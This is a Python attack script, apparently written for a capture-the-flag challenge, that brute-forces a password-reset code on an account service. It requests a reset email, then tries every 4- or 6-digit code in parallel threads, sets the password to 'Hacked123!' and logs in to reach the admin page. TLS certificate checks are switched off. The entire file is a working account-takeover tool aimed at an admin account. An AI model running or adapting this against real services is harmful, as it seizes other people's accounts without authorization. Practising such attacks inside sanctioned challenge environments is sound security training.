"""Brute-force a reset code for 账号中心 (own-account calibration first, then admin).

Usage:
    python scripts/acct_brute.py --email probe@account.local --digits 4
    python scripts/acct_brute.py --email admin@account.local --digits 6 --start 0
"""
from __future__ import annotations

import os

import argparse
import concurrent.futures
import sys
import threading
import time

import httpx

T = os.environ.get("ACCT_URL", "https://80-b36fd4fd-0611-4fe5-b079-10c771157ae9.challenge.ctfplus.cn").rstrip("/")
NEW_PW = "Hacked123!"
_found = threading.Event()
_hit: list[str] = []


def make_client() -> httpx.Client:
    return httpx.Client(timeout=12, trust_env=False, verify=False, limits=httpx.Limits(max_connections=8))


def attempt(email: str, code: str) -> bool:
    if _found.is_set():
        return False
    try:
        with make_client() as c:
            r = c.post(f"{T}/reset", data={"email": email, "code": code, "password": NEW_PW})
            return r.status_code == 200
    except Exception:
        return False


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--email", required=True)
    ap.add_argument("--digits", type=int, default=4)
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--workers", type=int, default=16)
    ap.add_argument("--no-forgot", action="store_true", help="the caller already triggered /forgot")
    args = ap.parse_args()

    if not args.no_forgot:
        with make_client() as c:
            r = c.post(f"{T}/forgot", data={"email": args.email})
            print("forgot:", r.status_code, flush=True)

    total = 10 ** args.digits
    t0 = time.time()
    done = 0

    def worker(code: str) -> None:
        nonlocal done
        if _found.is_set():
            return
        if attempt(args.email, code):
            _hit.append(code)
            _found.set()
        done += 1

    width = args.digits
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.workers) as pool:
        for i in range(args.start, total):
            pool.submit(worker, str(i).zfill(width))
            if _found.is_set():
                break
            if (i - args.start) % 500 == 0:
                elapsed = time.time() - t0
                rate = (i - args.start + 1) / elapsed if elapsed else 0
                print(f"{i:>7}/{total} {rate:5.0f}/s {elapsed:6.1f}s", flush=True)

    if _hit:
        print("FOUND", _hit[0], flush=True)
        with make_client() as c:
            l = c.post(f"{T}/login", data={"email": args.email, "password": NEW_PW})
            print("login:", l.status_code, flush=True)
            if l.status_code == 302:
                adm = c.get(f"{T}/admin")
                print("admin:", adm.status_code, adm.text[:300], flush=True)
        return 0
    print("not found", flush=True)
    return 1


if __name__ == "__main__":
    sys.exit(main())

